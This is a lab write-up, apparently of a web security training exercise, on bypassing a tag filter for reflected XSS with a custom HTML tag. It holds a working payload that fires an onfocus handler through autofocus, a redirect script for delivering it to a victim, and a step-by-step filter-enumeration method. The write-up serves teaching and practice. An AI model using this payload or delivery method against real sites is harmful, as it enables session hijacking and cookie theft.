## Lab Information

- **Type:** Reflected XSS
    
- **Context:** HTML
    
- **Functionality:** Search
    
- **Filter:** All standard HTML tags are blocked
    
- **Exception:** Custom HTML tags are allowed
    
- **Goal:** Inject a custom tag that automatically executes `alert(document.cookie)`
    

---

## 1. Lab Description

This lab contains a **Reflected XSS** vulnerability in the search functionality.

The application blocks all standard HTML tags, making common payloads such as:

```html
<script>alert(1)</script>
```

unusable.

However, the filter allows **custom HTML tags**.

The objective is to:

1. Discover an allowed custom tag.
    
2. Find an event handler that can execute JavaScript.
    
3. Make the event trigger automatically.
    
4. Execute:
    

```javascript
alert(document.cookie)
```

---

## 2. Identify the Reflection

The vulnerable parameter is:

```text
search
```

For example:

```http
GET /?search=<script>
```

The application returned:

```text
Tag is not allowed
```

This confirms that the application is filtering HTML tags.

---

## 3. Enumerate Allowed Tags

Instead of trying random XSS payloads, I used **Burp Intruder** to enumerate different HTML tags.

Most standard tags were blocked.

One of the allowed tags was:

```html
<customtag>
```

This was the key discovery.

The important lesson is:

> When a filter blocks known HTML tags, enumerate the filter's allowed tag set instead of assuming every tag is blocked.

---

## 4. Test JavaScript Execution

After finding:

```html
<customtag>
```

I tested event handlers.

The following payload worked:

```html
<customtag onfocus=alert(document.cookie) tabindex=1 autofocus>
```

---

## 5. Understanding the Payload

### Custom tag

```html
<customtag>
```

The tag is allowed by the application's filter.

---

### `onfocus`

```html
onfocus=alert(document.cookie)
```

This executes JavaScript when the element receives focus.

---

### `tabindex`

```html
tabindex=1
```

Makes the element focusable.

Without a focusable element, `onfocus` would not be useful.

---

### `autofocus`

```html
autofocus
```

Automatically focuses the element when the page loads.

This allows the JavaScript to execute without requiring the victim to manually interact with the element.

---

## 6. Final Payload

The working payload was:

```html
<customtag onfocus=alert(document.cookie) tabindex=1 autofocus>
```

The execution flow is:

```text
<customtag>
     ↓
Allowed by filter
     ↓
onfocus
     ↓
tabindex makes element focusable
     ↓
autofocus triggers automatically
     ↓
alert(document.cookie)
```

---

## 7. Using Exploit Server

Because the lab requires the payload to execute in the victim's browser, I used the **Exploit Server**.

The Exploit Server body contained:

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Ccustomtag%20onfocus%3Dalert%28document.cookie%29%20tabindex%3D1%20autofocus%3E';
</script>
```

The URL-encoded payload:

```text
%3Ccustomtag%20onfocus%3Dalert%28document.cookie%29%20tabindex%3D1%20autofocus%3E
```

decodes to:

```html
<customtag onfocus=alert(document.cookie) tabindex=1 autofocus>
```

---

## 8. Complete Attack Flow

```text
Attacker
   ↓
Exploit Server
   ↓
JavaScript redirects victim
   ↓
/?search=<customtag ...>
   ↓
Search parameter reflected
   ↓
Application checks tag
   ↓
<customtag> is allowed
   ↓
Browser creates custom element
   ↓
autofocus
   ↓
onfocus fires
   ↓
alert(document.cookie)
```

---

## 9. Why the Initial `<script>` Failed

Testing:

```html
<script>
```

returned:

```text
Tag is not allowed
```

This means the application has an allow/deny mechanism for HTML tags.

Therefore:

```text
<script>
<img>
<svg>
...
```

may be blocked.

But the filter did not block:

```html
<customtag>
```

So the attack moved from:

```text
Standard HTML XSS
```

to:

```text
Custom HTML tag + event handler
```

---

## 10. Important WAF/Filter Enumeration Methodology

When facing an HTML tag allowlist/blocklist:

### Step 1 — Confirm filtering

Try:

```html
<script>
```

If you get:

```text
Tag is not allowed
```

the application is filtering tags.

### Step 2 — Enumerate tags

Use Burp Intruder to test different HTML tags.

### Step 3 — Find an allowed custom tag

Example:

```html
<customtag>
```

### Step 4 — Test event handlers

Look for an event that can execute JavaScript.

Example:

```html
onfocus
```

### Step 5 — Make the event automatic

Use:

```html
tabindex=1 autofocus
```

### Step 6 — Build the final payload

```html
<customtag onfocus=alert(document.cookie) tabindex=1 autofocus>
```

### Step 7 — Deliver through Exploit Server

Redirect the victim to the vulnerable URL containing the encoded payload.

---

## 11. Key Takeaways

### Don't assume all tags are blocked

A filter may block known/standard tags while allowing arbitrary custom elements.

### Enumerate instead of guessing

Burp Intruder can quickly identify which tags are accepted.

### Event handlers are often the real execution point

Finding an allowed tag is only half of the solution.

You also need an event handler such as:

```text
onfocus
```

### Automatic execution matters

The lab requires the payload to execute without user interaction.

Therefore:

```text
tabindex + autofocus
```

turns:

```text
onfocus
```

into an automatic trigger.

---

## Final Payload

### HTML payload

```html
<customtag onfocus=alert(document.cookie) tabindex=1 autofocus>
```

### Exploit Server body

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Ccustomtag%20onfocus%3Dalert%28document.cookie%29%20tabindex%3D1%20autofocus%3E';
</script>
```

---

## Final Summary

|Component|Finding|
|---|---|
|Vulnerability|Reflected XSS|
|Context|HTML|
|Input|`search`|
|Filter|HTML tag filtering|
|Standard tags|Blocked|
|Allowed tag|`<customtag>`|
|Event|`onfocus`|
|Automatic trigger|`autofocus`|
|Focusability|`tabindex=1`|
|JavaScript|`alert(document.cookie)`|
|Delivery|Exploit Server|
|Result|Cookie displayed in alert|

### Core Lesson

> **When all standard HTML tags are blocked, enumerate the filter and look for custom tags. A custom element can still support event handlers, allowing XSS if the filter does not properly restrict attributes.**